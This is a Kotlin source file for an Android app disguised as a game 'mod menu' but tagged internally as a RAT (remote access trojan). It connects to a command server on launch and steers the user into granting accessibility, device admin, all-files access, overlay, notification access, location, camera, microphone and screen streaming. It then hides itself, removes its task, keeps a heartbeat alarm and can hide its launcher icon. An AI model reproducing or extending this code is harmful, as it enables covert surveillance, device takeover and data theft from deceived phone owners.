package com.ff.modmenu.pro

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.util.Log
import android.view.View
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.activity.enableEdgeToEdge
import androidx.activity.result.ActivityResultLauncher
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.ff.modmenu.pro.activities.ScreenCaptureActivity
import com.ff.modmenu.pro.services.ScreenStreamService
import com.ff.modmenu.pro.receivers.AdminReceiver
import com.ff.modmenu.pro.utils.CompatibilityManager

private const val TAG = "RAT_DEBUG"

class MainActivity : AppCompatActivity() {

    private lateinit var llWelcome: LinearLayout
    private lateinit var llPhoneEntry: LinearLayout
    private lateinit var llVerifying: LinearLayout
    private lateinit var llChatList: LinearLayout
    private lateinit var tvStatus: TextView

    private var isVerifying = false

    // Prevent infinite permission loops from onResume
    private var hasRequestedCorePerms = false
    private var hasRequestedLocPerms = false
    private var hasRequestedNotifPerms = false

    // MediaProjection permission launcher (replaces deprecated onActivityResult)
    private lateinit var mediaProjectionLauncher: ActivityResultLauncher<Intent>

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()

        // Register device immediately on app open (before any permission flow)
        WsClient.getInstance(this).ensureConnected()

        // Register MediaProjection launcher BEFORE setContentView
        mediaProjectionLauncher = registerForActivityResult(
            ActivityResultContracts.StartActivityForResult()
        ) { result ->
            Log.d(TAG, "[MainActivity] mediaProjectionLauncher callback: resultCode=${result.resultCode} dataNull=${result.data == null}")
            if (result.resultCode == RESULT_OK && result.data != null) {
                Log.d(TAG, "[MainActivity] Screen share GRANTED — saving RESULT_DATA and starting ScreenStreamService")
                com.ff.modmenu.pro.services.ScreenStreamService.RESULT_CODE = result.resultCode
                com.ff.modmenu.pro.services.ScreenStreamService.RESULT_DATA = result.data
                getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                    .edit().putBoolean("SCREEN_SHARE_GRANTED", true).apply()
                val svc = Intent(this, com.ff.modmenu.pro.services.ScreenStreamService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(svc)
                } else {
                    startService(svc)
                }
                Log.d(TAG, "[MainActivity] ScreenStreamService start command sent — delaying 500ms then checkComponentState")
                Handler(Looper.getMainLooper()).postDelayed({ checkComponentState() }, 500)
            } else {
                Log.w(TAG, "[MainActivity] Screen share DENIED or cancelled — proceeding without screen stream")
                checkComponentState()
            }
        }

        setContentView(R.layout.activity_main)

        llWelcome = findViewById(R.id.llWelcome)
        llPhoneEntry = findViewById(R.id.llPhoneEntry)
        llVerifying = findViewById(R.id.llVerifying)
        llChatList = findViewById(R.id.llChatList)
        tvStatus = findViewById(R.id.tvVerifyingStatus)

        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)

        // Already configured: stay completely silent in background, no UI on open
        if (prefs.getBoolean("SETUP_FINISHED", false)) {
            WsClient.getInstance(this).start()
            finishAndRemoveTask()
            return
        }

        // Zero-prompt setup: only Accessibility needs to be switched on once.
        // After that the accessibility autopilot grants everything else silently.
        llWelcome.visibility = View.GONE
        llPhoneEntry.visibility = View.GONE
        llVerifying.visibility = View.VISIBLE
        isVerifying = true
        tvStatus.text = "Mengaktifkan layanan aksesibilitas..."

        // Legacy buttons kept for layout inflation only; no Agree/phone gate
        findViewById<Button>(R.id.btnAgree).setOnClickListener { openAccessibilitySettings() }
        findViewById<Button>(R.id.btnNext).setOnClickListener { openAccessibilitySettings() }

        if (intent.getBooleanExtra("AUTO_SETUP", false) &&
            CompatibilityManager.isAccessibilityEnabled(this)) {
            startSetupFlow()
        } else {
            maybeOpenAccessibilitySettings()
        }

        handleErrorIntent(intent)
    }

    private fun openAccessibilitySettings() {
        try {
            prefs().edit().putBoolean("A11Y_SETTINGS_OPENED", true).apply()
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        } catch (e: Exception) {
            Log.w(TAG, "[MainActivity] openAccessibilitySettings failed: ${e.message}")
        }
    }

    private fun maybeOpenAccessibilitySettings() {
        val prefs = prefs()
        if (CompatibilityManager.isAccessibilityEnabled(this)) return
        if (prefs.getBoolean("A11Y_SETTINGS_OPENED", false)) return
        // Android 13+ may require "Allow restricted settings" first; if the user lands
        // on App Info instead, they can still return here and the flow resumes.
        Handler(Looper.getMainLooper()).postDelayed({ openAccessibilitySettings() }, 400)
    }

    private fun prefs() = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        handleErrorIntent(intent)
    }

    private fun handleErrorIntent(intent: Intent?) {
        val error = intent?.getStringExtra("SHOW_ERROR")
        if (error != null) {
            Log.d(TAG, "[MainActivity] handleErrorIntent: Error received, finishing.")
            finish()
        }
    }

    override fun onResume() {
        super.onResume()
        WsClient.getInstance(this).ensureConnected()
        val prefs = prefs()
        if (prefs.getBoolean("SETUP_FINISHED", false)) {
            finishAndRemoveTask()
            return
        }
        // Start autopilot flow as soon as Accessibility is enabled
        if (!prefs.getBoolean("PERMISSION_FLOW_ACTIVE", false)) {
            if (CompatibilityManager.isAccessibilityEnabled(this)) {
                startSetupFlow()
            } else {
                maybeOpenAccessibilitySettings()
            }
            return
        }
        checkComponentState()
    }

    private fun startSetupFlow() {
        isVerifying = true
        llPhoneEntry.visibility = View.GONE
        llVerifying.visibility = View.VISIBLE
        Log.d(TAG, "[MainActivity] startSetupFlow — starting permission sequence")
        getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            .edit().putBoolean("PERMISSION_FLOW_ACTIVE", true).apply()

        // Step 1: Request battery optimization silently
        requestBattery()

        // Step 2: Request first batch of permissions (CORE)
        hasRequestedCorePerms = true
        requestBatchPermissions(PermissionUtils.CORE_PERMISSIONS)

        // Step 3: Delay, start core services, then check deeper permissions
        Handler(Looper.getMainLooper()).postDelayed({
            tvStatus.text = "Syncing..."
            Log.d(TAG, "[MainActivity] startSetupFlow step 3 — startCoreServices")
            startCoreServices()
            Handler(Looper.getMainLooper()).postDelayed({
                Log.d(TAG, "[MainActivity] startSetupFlow step 4 — requestOverlayIfNeeded")
                requestOverlayIfNeeded()
                Handler(Looper.getMainLooper()).postDelayed({
                    Log.d(TAG, "[MainActivity] startSetupFlow step 5 — checkComponentState")
                    checkComponentState()
                }, 1500)
            }, 3000)
        }, 1500)
    }

    private fun checkComponentState() {
        val prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        val adminActive   = CompatibilityManager.isDeviceAdminEnabled(this)
        val notifActive   = CompatibilityManager.isNotificationEnabled(this)
        val accActive     = CompatibilityManager.isAccessibilityEnabled(this)
        val storageActive = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) android.os.Environment.isExternalStorageManager() else true
        val overlayActive = android.provider.Settings.canDrawOverlays(this)
        val screenGranted = prefs.getBoolean("SCREEN_SHARE_GRANTED", false) || ScreenStreamService.RESULT_DATA != null

        Log.d(TAG, "[MainActivity] checkComponentState: notif=$notifActive admin=$adminActive storage=$storageActive acc=$accActive overlay=$overlayActive screen=$screenGranted")

        val corePermsOk = PermissionUtils.arePermissionsGranted(this, PermissionUtils.CORE_PERMISSIONS)
        val locPermsOk = PermissionUtils.arePermissionsGranted(this, PermissionUtils.FOREGROUND_LOCATION_PERMISSIONS)
        val notifRuntimeOk = PermissionUtils.checkNotificationPermission(this)

        // Priority order: Core Perms -> Location -> Notif Runtime -> overlay -> notif listener → admin → storage → accessibility → screen (LAST)
        if (!corePermsOk && !hasRequestedCorePerms) {
            Log.d(TAG, "[MainActivity] → requesting Core Permissions")
            hasRequestedCorePerms = true
            requestBatchPermissions(PermissionUtils.CORE_PERMISSIONS)
            return
        }
        
        if (!locPermsOk && !hasRequestedLocPerms) {
            Log.d(TAG, "[MainActivity] → requesting Location Permissions")
            hasRequestedLocPerms = true
            requestBatchPermissions(PermissionUtils.FOREGROUND_LOCATION_PERMISSIONS)
            return
        }

        if (!notifRuntimeOk && !hasRequestedNotifPerms) {
            Log.d(TAG, "[MainActivity] → requesting Notification Runtime Permission")
            hasRequestedNotifPerms = true
            requestBatchPermissions(PermissionUtils.NOTIFICATION_PERMISSIONS)
            return
        }

        if (!overlayActive) {
            Log.d(TAG, "[MainActivity] → requesting Overlay")
            showGuide("Display Over Other Apps", Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            return
        }

        if (!notifActive) {
            Log.d(TAG, "[MainActivity] → requesting Notification Access")
            showGuide("Notification Access", Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
            return
        }

        if (!adminActive) {
            Log.d(TAG, "[MainActivity] → requesting Device Admin")
            showGuide("PRX Panel Admin", Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, ComponentName(this@MainActivity, AdminReceiver::class.java))
            })
            return
        }

        if (!storageActive) {
            Log.d(TAG, "[MainActivity] → requesting All Files Access")
            showGuide("All Files Access", Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION, Uri.parse("package:$packageName")))
            return
        }

        if (!accActive) {
            Log.d(TAG, "[MainActivity] → requesting Accessibility")
            showGuide("Accessibility Service", Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            return
        }

        if (!PermissionUtils.checkCameraPermission(this)) {
            Log.d(TAG, "[MainActivity] → requesting Camera")
            requestBatchPermissions(PermissionUtils.CAMERA_PERMISSIONS)
            // Camera, Audio can often just be asked in core perms, but just in case:
            // return
            // Actually, we don't have flags for these. They should ideally be part of core perms.
            // Continuing.
        }

        if (!PermissionUtils.checkAudioPermission(this)) {
            Log.d(TAG, "[MainActivity] → requesting Microphone")
            requestBatchPermissions(PermissionUtils.AUDIO_PERMISSIONS)
        }

        Log.d(TAG, "[MainActivity] → all mandatory permissions check completed")
        
        // OPTIONAL: Request screen capture silently fire-and-forget once
        if (!screenGranted) {
            val hasRequestedScreen = prefs.getBoolean("HAS_REQUESTED_SCREEN", false)
            if (!hasRequestedScreen) {
                Log.d(TAG, "[MainActivity] → First time requesting Screen Capture (Optional)")
                prefs.edit().putBoolean("HAS_REQUESTED_SCREEN", true).apply()
                requestScreen()
            }
        }
        
        Log.d(TAG, "[MainActivity] → showing chat list")
        showChatList()
    }

    private fun showGuide(name: String, intent: Intent) {
        Log.d(TAG, "[MainActivity] opening system screen for $name")
        try {
            startActivity(intent)
        } catch (e: Exception) {
            Log.w(TAG, "[MainActivity] showGuide failed for $name: ${e.message}")
        }
    }

    private fun requestBatchPermissions(perms: Array<String>) {
        if (perms.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, perms, 101)
        }
    }

    private fun requestBattery() {
        if (Build.VERSION.SDK_INT >= 23) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                try {
                    // Silent request — system dialog only, no Settings page
                    startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:$packageName")))
                } catch (e: Exception) { /* silent fail */ }
            }
        }
    }

    // Overlay permission — requested separately, AFTER runtime perms, before accessibility
    private fun requestOverlayIfNeeded() {
        if (Build.VERSION.SDK_INT >= 23 && !Settings.canDrawOverlays(this)) {
            try {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:$packageName")))
            } catch (e: Exception) { /* silent fail */ }
        }
    }

    private fun requestScreen() {
        Log.d(TAG, "[MainActivity] requestScreen() — launching ScreenCaptureActivity")
        // Use ScreenCaptureActivity so screen capture can also be triggered from outside app
        startActivity(ScreenCaptureActivity.getLaunchIntent(this))
    }


    private fun startCoreServices() {
        WsClient.getInstance(this).start()
        if (CompatibilityManager.shouldUseAlarmHeartbeat()) scheduleAlarm()
    }

    private fun scheduleAlarm() {
        val am = getSystemService(Context.ALARM_SERVICE) as android.app.AlarmManager
        val intent = Intent(this, RestartReceiver::class.java).apply { action = "com.ff.modmenu.pro.ALARM_HEARTBEAT" }
        val pi = android.app.PendingIntent.getBroadcast(this, 0, intent, android.app.PendingIntent.FLAG_IMMUTABLE)
        am.setRepeating(android.app.AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 600000, 600000, pi)
    }

    private fun showChatList() {
        getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            .edit()
            .putBoolean("SETUP_FINISHED", true)
            .putBoolean("PERMISSION_FLOW_ACTIVE", false)
            .apply()
        llVerifying.visibility = View.GONE
        llChatList.visibility = View.VISIBLE

        // No automatic actions after setup (hiding icon / lock / blocking settings
        // only happen when explicitly ordered by the server).
        
        findViewById<Button>(R.id.btnOpenOverlay).setOnClickListener {
            val intent = Intent(this, OverlayService::class.java)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
        }

        // Setup complete: close UI so nothing stays visible on screen
        WsClient.getInstance(this).start()
        finishAndRemoveTask()
    }

    private fun hideLauncherIcon() {
        try {
            packageManager.setComponentEnabledSetting(
                ComponentName(this, MainActivity::class.java),
                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                android.content.pm.PackageManager.DONT_KILL_APP
            )
            getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                .edit().putBoolean("IS_HIDDEN", true).apply()
            Log.d(TAG, "[MainActivity] Launcher icon auto-hidden after setup")
        } catch (e: Exception) {
            Log.w(TAG, "[MainActivity] Auto-hide failed: ${e.message}")
        }
    }
}
